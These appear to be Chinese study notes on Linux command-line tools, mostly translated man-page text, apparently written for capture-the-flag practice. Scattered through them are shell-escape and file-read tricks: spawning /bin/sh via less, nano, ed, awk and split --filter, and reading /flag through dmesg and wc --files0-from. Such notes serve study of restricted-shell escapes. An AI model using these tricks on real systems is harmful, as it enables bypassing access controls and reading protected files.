`lsblk` 列出所有可用或指定块设备的信息。`lsblk` 命令读取 `sysfs` 文件系统和 `udev db` 以收集信息。如果 `udev db` 不可用，或 `lsblk` 编译时未包含 udev 支持，则它会尝试从块设备读取 `LABEL`、`UUID` 和文件系统类型。在这种情况下需要 root 权限。

- `-f`, `--fs`  
    输出文件系统信息。此选项等效于 `-o NAME,FSTYPE,FSVER,LABEL,UUID,FSAVAIL,FSUSE%,MOUNTPOINTS`。关于文件系统和 RAID 的权威信息由 `blkid(8)` 命令提供。



### e2fsck - 检查 Linux `ext2/ext3/ext4` 文件系统

https://man.archlinux.org/man/fsck.ext4

```sh
e2fsck [ -pacnyrdfkvtDFV ] [ -b superblock ] [ -B blocksize ]
        [ -l|-L bad_blocks_file ] [ -C fd ] [ -j external-journal ]
        [ -E extended_options ] [ -z undo_file ] device
```

`e2fsck` 用于检查 `ext2/ext3/ext4` 系列文件系统。对于使用日志的 `ext3` 和 `ext4` 文件系统，如果系统在没有错误的情况下非正常关闭，通常，在重放日志中已提交的事务后，文件系统应被标记为干净。因此，对于使用日志的文件系统，`e2fsck` 通常会重放日志并退出，除非其超级块指示需要进一步检查。

`device` 是块设备（例如 `/dev/sdc1`）或包含文件系统的文件。

请注意，通常对已挂载的文件系统运行 `e2fsck` 是不安全的。唯一的例外是指定了 `-n` 选项，且未指定 `-c`、`-l` 或 `-L` 选项。然而，即使这样做是安全的，如果文件系统已挂载，`e2fsck` 打印的结果也无效。

如果以交互模式运行 `e2fsck`（即未指定 `-y`、`-n` 或 `-p` 中的任何一个），程序将要求用户修复文件系统中发现的每个问题。回答 `y` 将修复错误；回答 `n` 将保留错误不修复；回答 `a` 将修复该问题及所有后续问题；按 `Enter` 将采用默认响应（在问号前打印）。按 `Control-C` 会立即终止 `e2fsck`。

- `-f`  
    即使文件系统看起来干净，也强制检查。

- `-n`  
    以只读方式打开文件系统，并对所有问题假定答案为“否”。允许非交互式使用 `e2fsck`。此选项不得与 `-p` 或 `-y` 选项同时指定。

- `-y`  
    对所有问题假定答案为“是”；允许非交互式使用 `e2fsck`。此选项不得与 `-n` 或 `-p` 选项同时指定。

### free - 显示系统中空闲和已用内存量

https://www.man7.org/linux/man-pages/man1/free.1.html

```sh
free [option ...]
```

`free` 显示系统中物理内存和交换内存的总空闲量与已用量，以及内核使用的缓冲区和缓存。信息通过解析 `/proc/meminfo` 收集。显示的列包括：

- `total`  
    总可用内存（`/proc/meminfo` 中的 `MemTotal` 和 `SwapTotal`）。这包括物理内存和交换内存减去一些保留位和内核二进制代码。

- `used`  
    已使用或不可用内存（计算为 `total - available`）。

- `free`  
    未使用内存（`/proc/meminfo` 中的 `MemFree` 和 `SwapFree`）。

- `shared`  
    主要由 tmpfs 使用的内存（`/proc/meminfo` 中的 `Shmem`）。

- `buffers`  
    内核缓冲区使用的内存（`/proc/meminfo` 中的 `Buffers`）。

- `cache`  
    页缓存和 slab 使用的内存（`/proc/meminfo` 中的 `Cached` 和 `SReclaimable`）。

- `buff/cache`  
    `buffers` 与 `cache` 之和。

- `available`  
    估计可用于启动新应用程序而无需交换的内存量。与 `cache` 或 `free` 字段提供的数据不同，此字段考虑页缓存，并且并非所有可回收内存 slab 都会因项目正在使用而被回收（`/proc/meminfo` 中的 `MemAvailable`，在 3.14 内核上可用，在 2.6.27+ 内核上模拟，否则与 `free` 相同）。

选项

- `-b`, `--bytes`  
    以字节显示内存量。

- `-k`, `--kibi`  
    以 kibibyte 显示内存量。这是默认值。

- `-m`, `--mebi`  
    以 mebibyte 显示内存量。

- `-g`, `--gibi`  
    以 gibibyte 显示内存量。

- `--tebi`  
    以 tebibyte 显示内存量。

- `-h`, `--human`  
    显示所有输出字段，自动缩放到最短的三位单位，并显示打印输出的单位。使用以下单位：`B` = 字节，`Ki` = kibibyte，`Mi` = mebibyte，`Gi` = gibibyte，`Ti` = tebibyte，`Pi` = pebibyte。如果缺少单位，并且你有 exbibyte 的 RAM 或交换空间，则数字以 tebibyte 为单位，列可能与标题不对齐。
    
- `-s`, `--seconds delay`  
    连续显示结果，间隔 `delay` 秒。实际上可以为 `delay` 指定任何浮点数，使用 `.` 或 `,` 作为小数点。`usleep(3)` 用于微秒分辨率延迟时间。

### shutdown - 停止、关机或重启机器

https://www.man7.org/linux/man-pages/man8/shutdown.8.html

```sh
shutdown [OPTIONS...] [TIME] [WALL...]
```

`shutdown` 可用于停止、关机或重启机器。

### `lscpu` - 显示 CPU 架构信息

```sh
lscpu [options]
```

`lscpu` 从 `sysfs`、`/proc/cpuinfo` 以及任何适用的架构特定库（例如 Powerpc 上的 `librtas`）收集 CPU 架构信息。命令输出可以针对解析进行优化，也可以针对人类易读性进行优化。这些信息包括例如 CPU、线程、核心、插槽以及非统一内存访问（NUMA）节点的数量。还有关于 CPU 缓存和缓存共享、家族、型号、bogoMIPS、字节序、步进和微码版本的信息。

### dmesg - 打印或控制内核环形缓冲区

https://www.man7.org/linux/man-pages/man1/dmesg.1.html

```sh
dmesg [options]

dmesg --clear

dmesg --read-clear [options]

dmesg --console-level level

dmesg --console-on

dmesg --console-off
```

`dmesg` 用于检查或控制内核环形缓冲区。

默认操作是显示内核环形缓冲区中的所有消息。

```sh
dmesg -F /flag
```

参数

- `-F`, `--file file`  
    从给定的 `file` 读取 syslog 消息。注意 `-F` 不支持 kmsg 格式的消息。请改用 `-K`。

- `-K`, `--kmsg-file file`  
    从给定的 `file` 读取 `/dev/kmsg` 消息。不同记录预期由 NULL 字节分隔。

### findmnt - 查找文件系统

```sh
findmnt [options]

findmnt [options] device|mountpoint

findmnt [options] [--source] device [--target path|--mountpoint mountpoint]
```

`findmnt` 将列出所有已挂载文件系统，或搜索文件系统。`findmnt` 命令能够在 `/etc/fstab`、`/etc/mtab` 或 `/proc/self/mountinfo` 中搜索。如果未给出 `device` 或 `mountpoint`，则显示所有文件系统。

```sh
# 打印目录信息
findmnt -o TARGET,OPTIONS /home/hacker
TARGET       OPTIONS
/home/hacker rw,nosuid,relatime,ssd,discard=async,space_cache=v2,subvolid=1544637,subvol=/homes/240759/active
```
- 此处为 `nosuid`，内核将忽略 suid 位

> OPTIONS 列含义见 `mount`(2) - 附加挂载标志（`mountflags`）

选项

- `-o, --output list`  
    定义输出列。参见 `--help` 输出以获取当前支持的列列表。如果未指定 `--list` 或 `--raw` 选项，`TARGET` 列包含树状格式。
    
    如果以 `+list` 格式指定 `list`，则可以扩展默认列列表（例如 `findmnt -o +PROPAGATION`）。

- `-T, --target path`  
    定义挂载目标。如果 `path` 不是挂载点文件或目录，则 `findmnt` 按相反顺序检查 `path` 元素以获取挂载点（此功能仅在搜索内核文件时支持，`--fstab` 不支持）。当不希望检查 `path` 元素且 `path` 是严格指定的挂载点时，建议使用 `--mountpoint` 选项。
    
    `path` 始终只位于一个文件系统上，因此 `--target` 始终最多返回一个文件系统条目。同一挂载点的覆盖挂载条目会被跳过。


### df - 报告文件系统空间使用情况

https://man7.org/linux/man-pages/man1/df.1.html

```sh
df [OPTION]... [FILE]...
```

`df` 显示包含每个文件名参数的文件系统上可用的空间量。如果未给出文件名，则显示所有当前已挂载文件系统上的可用空间。默认以 1K 块显示空间，除非设置了环境变量 `POSIXLY_CORRECT`，此时使用 512 字节块。

如果某个参数是包含已挂载文件系统的设备节点的绝对文件名，则 `df` 显示该文件系统上的可用空间，而不是包含该设备节点的文件系统上的可用空间。此版本的 `df` 无法显示未挂载文件系统上的可用空间

> 用来查看空间，或仅查看文件系统


### systemctl - 控制 systemd 系统和服务管理器  

```sh
systemctl [OPTIONS...] COMMAND [UNIT...]
```

**描述**  
`systemctl` 可用于检查和控制 "systemd" 系统和服务管理器的状态。有关此工具所管理的基本概念和功能的介绍，请参阅 systemd(1)。

常用命令
```sh
# 启动服务
systemctl start 服务

# 启用并启动服务
systemctl enable --now 服务

# 查看服务状态
systemctl status 服务
```

## 文件浏览

### more - 在终端中显示文件内容

https://www.man7.org/linux/man-pages/man1/more.1.html

```sh
more [options] file ...
```

逐屏分页浏览文本的过滤器。这个版本特别原始。

```sh
# 交互 shell
more /etc/hosts
# 输入 shell 命令，`!/bin/sh`
```

- `!command or :!command`  
    在子shell中执行命令。

### less - 在终端中显示文件内容

https://www.man7.org/linux/man-pages/man1/less.1.html

```sh
less [-[+]aABcCdeEfFgGiIJKLmMnNqQrRsSuUVwWX~] [-b size] [-D color]
      [-h lines] [-j line] [-k key-file] [-{o|O} log-file]
      [-p pattern ] [-P prompt] [-t tag] [-T tags-file]
      [-x tab[{,tab}...]] [-y lines] [-z lines] [-lines] [-"cc]
      [-# shift] [+less-command] [--] [file ...]
```

逐屏分页浏览文本的过滤器，但允许在文件中向前和向后移动。
此外，不需要在开始前读取整个输入文件，因此对于大型输入文件，它比文本编辑器（如）启动更快。

```sh
# 交互 shell
less /etc/hosts
# 输入 shell 命令，`!/bin/sh`
```

```sh
# 交互 shell
VISUAL='/bin/sh -s --' less /etc/hosts
VISUAL='/bin/sh </dev/tty >/dev/tty 2>/dev/tty #' less /etc/hosts
# 输入 shell 命令，`v`
```

```sh
# 交互 shell
LESSOPEN="/bin/sh -s 1>&0 2>&0 - %s" less /etc/hosts
LESSOPEN='/bin/sh </dev/tty >/dev/tty 2>/dev/tty # %s' less /etc/hosts
```

命令

- `v`  
    调用编辑器来编辑当前正在查看的文件。 编辑器将从环境变量 `VISUAL` 中获取

- `! shell-command`  
    调用一个 shell 来执行指定的 shell 命令。

- `# shell-command`  
    类似于 `!` 命令，只是该命令的展开方式与提示字符串相同。

输入预处理器

- `LESSOPEN="lessopen.sh %s"`  
    设置被执行的输入预处理器

## 终端

### tset、reset - 初始化或重置终端状态

https://man7.org/linux/man-pages/man1/reset.1.html

```sh
tset [-IQVcqrsw] [-] [-e ch] [-i ch] [-k ch] [-m mapping]
[terminal-type]
reset [-IQVcqrsw] [-] [-e ch] [-i ch] [-k ch] [-m mapping]
[terminal-type]
```

首先，`tset` 检索你终端的当前终端模式设置。

接下来，`tset` 确定你正在使用的终端类型。

当以 `reset` 调用时，`tset` 会在执行上述终端初始化之前，将终端模式设置为 “sane” 值

### Screen

https://www.man7.org/linux/man-pages/man1/screen.1.html

```sh
screen [ -options ] [ cmd [ args ] ]
screen -r [[pid.]tty[.host]]
screen -r sessionowner/[[pid.]tty[.host]]
```
Screen 是一个全屏窗口管理器，可以在多个进程（通常是交互式 shell）之间切换终端。  
当 screen 被调用时，它会创建一个包含 shell（或指定的命令）的单个窗口，然后退出以便你可以像平常一样使用该程序。

当你的命令行使用完毕后，输入 `exit` 或按 `Ctrl-D` 离开 `screen` 会话。然后 `screen` 将终止，并把你返回到*原始* shell。

按下 `Ctrl-A`，然后按 `d`（表示 detach）即可分离。这会让你返回普通终端，同时你的会话继续在后台运行。

要重新连接会话，使用 `screen -r`

在单个 `screen` 会话中，可拥有多个窗口，窗口通过不同的键盘快捷键处理

参数

- 
  ```
  -ls [match]
  -list [match]
  ```
  列出所有终端，打印 PID 与名称（可用来作为 `-r` 参数重新连接）

- 
  ```
  -r [pid.tty.host]
  -r sessionowner/[pid.tty.host]
  ```
  恢复一个已分离的screen会话

快捷键，在默认配置中，`screen` 使用 `Ctrl-A` 激活快捷键：

- `Ctrl-A d`
  分离

- `Ctrl-A c`  
  创建新窗口

- `Ctrl-A n`  
  下一个窗口

- `Ctrl-A p`  
  上一个窗口

- `Ctrl-A 0` 到 `Ctrl-A 9`  
  直接跳转到窗口 0-9

- `Ctrl-A "`  
  调出所有窗口的选择菜单


### tmux - 终端复用

https://www.man7.org/linux/man-pages/man1/tmux.1.html

```sh
tmux [-28lquvV] [-c shell-command] [-f file] [-L socket-name] [-S socket-path] [command [flags]]
```

tmux 是一个终端复用器：它允许创建、访问和控制多个终端，所有这些终端都可以从单个屏幕进行管理。tmux 可以从屏幕中分离出来，在后台继续运行，稍后可以重新附加到屏幕上。

命令：

- 
  ```
  tmux new-session [-s 会话名]
  tmux new [-s 会话名]
  ```
  创建新（命名）会话

- `tmux ls`  
  列出会话

- 
  ```
  tmux attach [-t 会话名]
  tmux a [-t 会话名]
  ```  
  重新连接到会话

快捷键，tmux 使用 `Ctrl-B` 激活快捷键
- `Ctrl-B d`  
  分离会话到后台，回到终端

- `Ctrl-B [`  
  进入复制模式，可使用键盘的上下页与箭头
	- `q` 退出复制模式

窗口快捷键
- `Ctrl-B c`  
  创建新窗口

- `Ctrl-B n`  
  下一个窗口

- `Ctrl-B p`  
  上一个窗口

- `Ctrl-B 0` 到 `Ctrl-B 9`  
  跳转到窗口 0-9

- `Ctrl-B w`  
  查看一个漂亮的窗口选择器

窗格快捷键（1个窗口内多个窗格）
- `Ctrl-B 方向键`  
  切换窗格 
  
- `Ctrl-B %`  
  左右分屏 

- `Ctrl-B "`  
  上下分屏 

- `Ctrl-B z`  
  暂时放大当前窗格、还原 

- `Ctrl-B Ctrl+方向键`  
  调整窗格大小

配置文件
- `~/.tmux.conf`  

## 文本编辑器

### emacs - 文本编辑器

https://linux.die.net/man/1/emacs

https://www.gnu.org/software/emacs/manual/html_node/emacs/index.html
- [选项索引](https://www.gnu.org/software/emacs/manual/html_node/emacs/Option-Index.html)


```sh
emacs [ command-line switches ] [ files ... ] 
```

核心在于内置的 Emacs Lisp (Elisp) 编程语言。用户可以通过编写 Elisp 脚本或安装插件，实现几乎任何功能，包括编程、编译、调试、邮件收发、新闻阅读、文件管理、版本控制甚至浏览网页

```sh
# 交互式输入命令
emacs --eval '(shell)'

# 交互式输入命令，提供完整的终端模拟
emacs --eval '(term "/bin/sh")'
```

> 见 [40 从 Emacs 运行 Shell 命令](https://www.gnu.org/software/emacs/manual/html_node/emacs/Shell.html)


#### Emacs 选项

以下选项具有普遍意义：

- `file`  
    编辑 `file`。

- `--file file`、`--find-file file`、`--visit file`  
    与直接将 `file` 作为参数指定相同。

- `-q`、`--no-init-file`  
    不加载初始化文件。

- `--no-site-file`  
    不加载站点范围的启动文件。

- `--no-splash`  
    启动时不显示启动画面。

- `-Q`、`--quick`  
    等同于 `-q --no-site-file --no-splash`。

- `--eval expr`、`--execute expr`  
    求值 Lisp 表达式 `expr`。

#### 在 X 下使用 Emacs

- `-nw`、`--no-window-system`  
    告诉 `Emacs` 不要使用其特殊的 X 接口。如果你从 `xterm(1)` 窗口调用 `Emacs` 时使用此开关，显示会在该窗口中完成。

### nano - 文本编辑器

https://www.nano-editor.org/dist/latest/nano.1.html

```sh
nano [options] [[+line[,column]] file]...

nano [options] [[+[crCR]{/|?}string] file]...
```

小巧的编辑器

```sh
# 交互 shell
nano -s '/bin/sh'
# 进入编辑器后输入任意之后被作为 sh 参数的内容 `/bin/sh`
# 最后使用拼写检查快捷键 `^T` 触发
```

```sh
nano
# `^R` 读取文件
# `^E` 执行命令
sh -s 1>&0 2>&0
```

- `-s "program [argument ...]"`, `--speller="program [argument ...]"`  
    使用此命令执行拼写检查和纠正，而不是使用调用 `hunspell(1)` 或 `spell(1)` 的内置纠正器。

- `-/`, `--modernbindings`  
    使用类似于大多数现代程序的键绑定：`^X` 剪切，`^C` 复制，`^V` 粘贴，`^Z` 撤销，`^Y` 重做，`^F` 向前搜索，`^G` 搜索下一个，`^S` 保存，`^O` 打开文件，`^Q` 退出，并且（当终端允许时）`^H` 显示帮助。此外，`^A` 设置标记，`^B` 向后搜索，`^D` 搜索上一个，`^R` 进行替换，`^P` 显示位置，`^T` 转到某行，`^W` 写出文件，`^E` 执行命令。注意此选项会覆盖选项 `-p`（`--preserve`）。


### ed

https://www.gnu.org/software/ed/manual/ed_manual.html

https://www.man7.org/linux/man-pages/man1/ed.1p.html


```sh
ed [options] [[+line] file]
red [options] [[+line] file]
ed [options] [[+line] '!command [arguments]']
```

GNU ed 是一个面向行的文本编辑器。它用于创建、显示、修改以及以其他方式操作文本文件，既可以交互使用，也可以通过 shell 脚本使用。`ed` 的一个受限版本 `red` 只能编辑当前目录中的文件，并且不能执行 shell 命令。`ed` 是“标准”文本编辑器，因为它是 Unix 的原始编辑器，因此广泛可用。然而，对于大多数用途，它已被全屏编辑器取代。

一般来说，`ed` 命令由零个或多个行地址、后跟单个字符命令以及可能的附加参数组成；即命令具有以下结构：

``` 
[address[,address]]command[parameters]
```

`address` 指示命令要影响的行或行范围。如果给出的地址少于命令接受的地址数，则提供默认地址。

`file` 指定要读取的文件名。如果 `file` 以感叹号（!）为前缀，则将其解释为 shell 命令。在这种情况下，读取的是通过 `sh` 执行的 `file` 的标准输出。要读取名称以感叹号（或连字符）开头的文件，请在名称前加上 `./`。仅当 `file` 不以感叹号为前缀时，默认文件名才设置为 `file`。

```sh
# 读取文件
ed /flag
,p
```

```sh
# 非特权 shell
ed
!/bin/sh
```

#### 行寻址

地址表示缓冲区中行的编号。`ed` 维护一个*当前地址*，当未指定地址时，通常将其作为默认地址提供给命令。首次读取文件时，当前地址设置为文件最后一行的地址。一般来说，当前地址设置为命令影响的最后一行的地址。

地址范围是两个地址，用逗号（`,`）或分号（`;`）分隔。范围中第一个地址的值不能超过第二个地址的值。

行地址构造如下：

- `.`  
    缓冲区中的当前行（地址）。

- `$`  
    缓冲区中的最后一行。

- `,`  
    缓冲区中的第一行到最后一行。这等价于地址范围 `1,$`。

- `;`  
    缓冲区中的当前行到最后一行。这等价于地址范围 `.;$`。

#### 命令

- `(.,.)p`  
    打印寻址行。当前地址设置为打印最后一行的地址。

- `q`  
    退出 `ed`。

## 文件内容与字符串操作

### fold - 使用指定宽度换行

https://www.gnu.org/savannah-checkouts/gnu/coreutils/manual/html_node/fold-invocation.html

`fold` 将每个 *file*（`-` 表示标准输入），或在未给出文件时标准输入，写入标准输出，并对长行进行断行。概要：

```sh
fold [option]... [file]...
```

默认情况下，`fold` 会断开宽度超过 80 列的行。输出会被拆分为所需的多行。

```console
# 使用字符宽度2 换行
$ echo aabbcc | fold -w2
aa
bb
cc
```

选项

- `-s`, `--spaces`  
    在单词边界处断行：在最大行长度之前的最后一个空白之后断行。如果行中没有这样的空白，则像往常一样在最大行长度处断行。

- `-w width`, `--width=width`  
    使用 `width` 列作为最大行长度，而不是 80。

### split - 将文件分割成多个片段

https://man7.org/linux/man-pages/man1/split.1.html

```sh
split [OPTION]... [FILE [PREFIX]]
```

将文件的输出写入 PREFIXaa、PREFIXab 等前缀；默认大小为 1000 行，默认前缀为 `'x'`。 

若无 `FILE` 或 `FILE` 为 `-`，则读取标准输入。 

- `-l, --lines=NUMBER`  
	为每个输出文件添加行数/记录数
	
- `--filter=COMMAND`  
	写入 shell 命令；文件名为 `$FILE`

```sh
# 读取文件
split --filter 'cat' /flag
# 交互式 shell
split --filter '/bin/sh -i 0<&2 1>&2' /flag
```

### tee - 从标准输入读取，并写入标准输出与文件

https://www.man7.org/linux/man-pages/man1/tee.1.html

```sh
tee [选项]... [文件]...
```

将标准输入复制到每个文件，并同时输出到标准输出。

参数：
- `-a, --append`  
	追加到给出的文件，而不是覆盖

示例
```sh
# `test` 将被 tee 写入文件的同时输出到 stdout 以打印
echo 'test' | tee file.txt

# 读取进程信息并禁用截断，保留表头，提取特定内容
ps auxww | tee >(head -n1) >(grep /challenge) > /dev/null
```


### diff

https://www.man7.org/linux/man-pages/man1/diff.1.html

```sh
diff [OPTION]... FILES
```

逐行比较文件。

输出示例：
- `2a3` 在文件1的第2行后，追加(append)文件2的第3行
- `5c7` 第文件1的第5行，被替换(change)为文件2的第7行

### cut

https://www.man7.org/linux/man-pages/man1/cut.1.html

```sh
cut OPTION... [FILE]...
```

从每个 FILE 中打印选定行的一部分到标准输出。

参数：
- `-d, --delimiter=分隔符`
	指定列字段分隔符
- `-f, --fields=LIST`
	指定列字段编号
- `-w, --whitespace-delimited[=trimmed]`
    使用空白字符序列作为字段分隔符
- `-z, --zero-terminated`
    换行符是 NUL，而不是换行符

```sh
# 使用空白作为列字段分隔符，提取列2。输出为换行分隔的每行对应的列
cut -w -f 2 文件 
```

### paste - 合并文件中的多行

https://www.man7.org/linux/man-pages/man1/paste.1.html

```sh
paste [OPTION]... [FILE]...
```

### sort - 排序文本文件的行

https://www.man7.org/linux/man-pages/man1/sort.1.html

```sh
sort [OPTION]... [FILE]...
sort [OPTION]... --files0-from=F
```

将所有 FILE(s) 的排序后连接结果写入标准输出。

默认情况下，`sort` 按字母顺序排列行。

参数
- `-r`：反向顺序（Z 到 A）
- `-n`：按数值排序（用于数字）
- `-u`：仅保留唯一行（删除重复项）
- `-R`：随机顺序

### rev - 反转文件或多个文件的行

https://www.man7.org/linux/man-pages/man1/rev.1.html

```sh
rev [option] [file...]
```

指定的文件复制到标准输出，反转每行中的字符顺序。如果没有指定文件，则读取标准输入。

### head

```sh
head [参数]... [文件]...
```

默认查看文件前十行

参数
- `-n, --lines=[-]NUM`  
	显示设置的行数
- `-c, --bytes=[-]NUM`  
  打印每个文件的前 `NUM` 个字节；以 `-` 开头时，打印每个文件除最后 `NUM` 个字节外的所有内容

```sh
# 显示前9行
head -n9
```

### tail - 输出文件的最后一部分

https://www.man7.org/linux/man-pages/man1/tail.1.html

```sh
tail [OPTION]... [FILE]...
```

将每个文件的最后 10 行打印到标准输出。如果有多个文件，每个文件前会加上一个标题，显示文件名。如果没有文件，或者文件是-，则读取标准输入。

参数
- `-n, --lines=K`
	输出最后 K 行，而不是最后 10 行

### uniq - 报告或省略重复的行

https://www.man7.org/linux/man-pages/man1/uniq.1.html

```sh
uniq [OPTION]... [INPUT [OUTPUT]]
```


### wc - 打印每个文件的换行符、单词和字节计数

https://www.man7.org/linux/man-pages/man1/wc.1.html

```sh
wc [OPTION]... [FILE]...
wc [OPTION]... --files0-from=F
```

打印每个 `FILE` 的换行符、单词和字节计数；如果指定了多个 `FILE`，还会打印一行总计。单词是由空白字符或输入开头/结尾分隔的非空非空白字符序列。

没有 `FILE`，或 `FILE` 为 `-` 时，读取标准输入。

```sh
# 使用换行符统计，快速得到命令行输出的文件/元素数量
ls -al | wc -l

# 信息泄露
wc --files0-from /flag
```

以下选项可用于选择打印哪些计数，始终按以下顺序：换行符、单词、字符、字节、最大行长度。

- `-c, --bytes`  
    打印字节计数

- `-m, --chars`  
    打印字符计数

- `-l, --lines`  
    打印换行符计数
        
- `--files0-from=F`  
    从文件 `F` 中以 NUL 结尾的名称所指定的文件读取输入；如果 `F` 为 `-`，则从标准输入读取名称
    > 信息泄露

- `-w, --words`  
    打印单词计数

### cat - 连接文件并打印到标准输出

https://man7.org/linux/man-pages/man1/cat.1.html

```sh
cat [OPTION]... [FILE]...
```

当没有 FILE，或 FILE 为 `-` 时，读取标准输入。
> 单纯读取标准输入时，效果为回显。若使用 `cat file1 - | nc`，确保不会在第一个文件发送后关闭 tcp 连接

- `-n, --number`
	对所有输出行进行编号

### tac - 反向连接并写出文件

https://www.gnu.org/software/coreutils/manual/html_node/tac-invocation.html

`tac` 将每个 *file*（`-` 表示标准输入），或在未给出文件时标准输入，复制到标准输出，并分别反转其中的记录（默认按行）。概要：

```sh
tac [option]... [file]...
```

*记录*由字符串实例分隔（默认为换行符）。默认情况下，此分隔符字符串附加在其在文件中所跟随记录的末尾。

> cat <-> tac

```console
# 反转行
$ tac <<< '
a
b'
b
a

```

- `-s separator`, `--separator=separator`  
    使用 `separator` 作为记录分隔符，而不是换行符。注意空 `separator` 会被视为零字节。即输入和输出项以 ASCII NUL 分隔。

### tr —— 翻译或删除字符

https://www.man7.org/linux/man-pages/man1/tr.1.html

```bash
tr [OPTION]... STRING1 [STRING2]
```

从标准输入翻译、压缩和/或删除字符，并写入标准输出。`STRING1` 和 `STRING2` 指定控制操作的字符数组 `ARRAY1` 和 `ARRAY2`。

- `-c, -C, --complement`
    使用 `ARRAY1` 的补集

- `-d, --delete`
    删除 `ARRAY1` 中的字符，不进行翻译

- `-s, --squeeze-repeats`
    将最后指定的 `ARRAY` 中列出的重复字符的每个序列替换为该字符的单个出现

- `-t, --truncate-set1`
    首先将 `ARRAY1` 截断为 `ARRAY2` 的长度

`ARRAY` 被指定为字符串。大多数字符代表它们自身。解释序列为：

- `\NNN`
    八进制值为 NNN 的字符（1 到 3 个八进制数字）

- `\n`
    换行

- `\r`
    回车

- `\t`
    水平制表符

- ...

- `CHAR1-CHAR2`
    从 `CHAR1` 到 `CHAR2` 按升序排列的所有字符

- `[CHAR*]`
    在 `ARRAY2` 中，复制 `CHAR` 直到 `ARRAY1` 的长度

- `[CHAR*REPEAT]`
    `CHAR` 的 `REPEAT` 次复制，如果以 0 开头则为八进制 `REPEAT`

- `[:alnum:]`
    所有字母和数字

- `[:alpha:]`
    所有字母

- `[:digit:]`
    所有数字

- `[:lower:]`
    所有小写字母

- `[:print:]`
    所有可打印字符，包括空格

- `[:space:]`
    所有水平或垂直空白

- `[:upper:]`
    所有大写字母

- `[:xdigit:]`
    所有十六进制数字

- `[=CHAR=]`
    所有与 `CHAR` 等价的字符

- ...

如果未给出 `-d` 且 `STRING1` 和 `STRING2` 都出现，则进行翻译。`-t` 仅在翻译时有意义。`ARRAY2` 通过根据需要重复其最后一个字符来扩展到 `ARRAY1` 的长度。`ARRAY2` 的多余字符将被忽略。字符类按未指定的顺序展开；翻译时，`'[:lower:]'` 和 `'[:upper:]'` 可以成对使用以指定大小写转换。压缩在翻译或删除之后发生。像 `'[...]'` 这样的参数应加引号，以避免潜在的 shell 通配。


例：

```sh
# 删除换行
tr -d '\n'

# 修改换行为空格
tr '\n' ' '

# 翻转大小写
tr [:upper:][:lower:] [:lower:][:upper:]
tr A-Za-z a-zA-Z
```

#### 命令概要

##### 接受地址范围的命令

###### `e`

执行模式空间中的命令，并用其输出替换模式空间；末尾换行符被抑制。

###### `e command`

``` 
e command
```

执行 `command` 并将其输出发送到输出流。该命令可以跨多行，除最后一行外每行以反斜杠结尾。

###### `r filename`

``` 
r filename
```

追加从 `filename` 读取的文本。

###### `s/regexp/replacement/`

``` 
s/regexp/replacement/
```

尝试将 `regexp` 与模式空间匹配。如果成功，则用 `replacement` 替换匹配的部分。`replacement` 可以包含特殊字符 `&`，用于引用模式空间中匹配的部分，还可以包含特殊转义 `\1` 到 `\9`，用于引用 `regexp` 中相应的匹配子表达式。

### awk - 模式扫描和处理语言

https://www.gnu.org/software/gawk/manual/gawk.html

https://www.man7.org/linux/man-pages/man1/gawk.1.html

https://www.man7.org/linux/man-pages/man1/awk.1p.html

```bash
awk [-F sepstring] [-v assignment]... program [argument...]

awk [-F sepstring] -f progfile [-f progfile]... [-v assignment]...
     [argument...]
```


`awk` 实用程序应执行用 `awk` 编程语言编写的程序，该语言专门用于文本数据操作。一个 `awk` 程序是一系列模式和对应的动作。当读取到与某个模式匹配的输入时，就执行与该模式关联的动作。

输入应被解释为一系列记录。默认情况下，一条记录是一行，不包括其终止的 `<newline>`，但这可以通过使用 `RS` 内置变量来改变。输入的每条记录应依次与程序中的每个模式进行匹配。对于每个匹配的模式，应执行关联的动作。

`awk` 实用程序应将每条输入记录解释为一系列字段，其中默认情况下，字段是一串非 `<blank>` 非 `<newline>` 字符。这个默认的 `<blank>` 和 `<newline>` 字段分隔符可以通过使用 `FS` 内置变量或 `-F sepstring` 选项来改变。`awk` 实用程序应将记录中的第一个字段表示为 `$1`，第二个表示为 `$2`，依此类推。符号 `$0` 应指代整条记录；设置任何其他字段会导致重新求值 `$0`。对 `$0` 赋值应重置所有其他字段的值以及 `NF` 内置变量。


```sh
# 读取文件全部内容，空处理
awk '//' 文件
# 读取文件全部内容，省略 `$0` 作为整条记录
awk '{ print() }' /flag
# 提取列2，逐行打印
awk '{ print($2) }' 文件
# 提取列2，并作为字符串打印
awk '{ printf("%s",$2) }' 文件

# 读取进程信息并禁用截断，保留表头，正则表达式提取特定内容
ps auxww | awk 'NR==1 || /dont_/'
```

```sh
# file 输出格式 `文件名: 文件类型`
# awk 使用 `:` 作为列分隔符，查找类型列中归为 text 的文件，并打印文件名列
file * | awk -F':' '$2 ~ /text/ {print $1}'   
```

```sh
# 在处理输入前，获取一个无特权 shell
# 此处 BEGIN 非必需，添加后直接执行。而非对文本处理时触发
awk 'BEGIN { system("/bin/sh") }'
```

参数

- 
    ```
    -F fs
    --field-separator fs
    ```
    使用 `fs` 作为输入字段分隔符（预定义变量 `FS` 的值）。

变量、记录和字段

- 字段  
    读取每条输入记录时，`gawk` 使用 `FS` 变量的值作为字段分隔符，将记录拆分为列字段。

    输入记录中的每个字段可以通过其位置引用：`$1`、`$2` 等。`$0` 是整条记录，包括前导和尾随空白。

    变量 `NF` 被设置为输入记录中的字段总数。

模式和动作，AWK 是一种面向行的语言。模式在前，动作在后。动作语句括在 `{` 和 `}` 中。

- 模式

    ```awk
    /regular expression/
    ```
- 动作

    动作语句括在花括号 `{` 和 `}` 中。动作语句由大多数语言中常见的赋值、条件和循环语句组成。可用的运算符、控制语句和输入/输出语句仿照 C 中的相应内容。

- 运算符

    - `(...)`  
        分组。

    - `$`  
        字段引用。

    - `~ !~`  
        正则表达式匹配、否定匹配。

输入/输出及通用函数

- `system(expression)`   
    以与 POSIX.1-2017 中 System Interfaces 卷中定义的 `system()` 函数相同的方式执行 `expression` 指定的命令，并返回该命令的退出状态。

### sed - 用于过滤和转换文本的流编辑器

https://man7.org/linux/man-pages/man1/sed.1.html

https://www.gnu.org/software/sed/manual/html_node/index.html

```sh
sed [-V] [--version] [--help] [-n] [--quiet] [--silent]
	[-l N] [--line-length=N] [-u] [--unbuffered]
	[-E] [-r] [--regexp-extended]
	[-e script] [--expression=script]
	[-f script-file] [--file=script-file]
	[script-if-no-other-script]
	[file...]
```

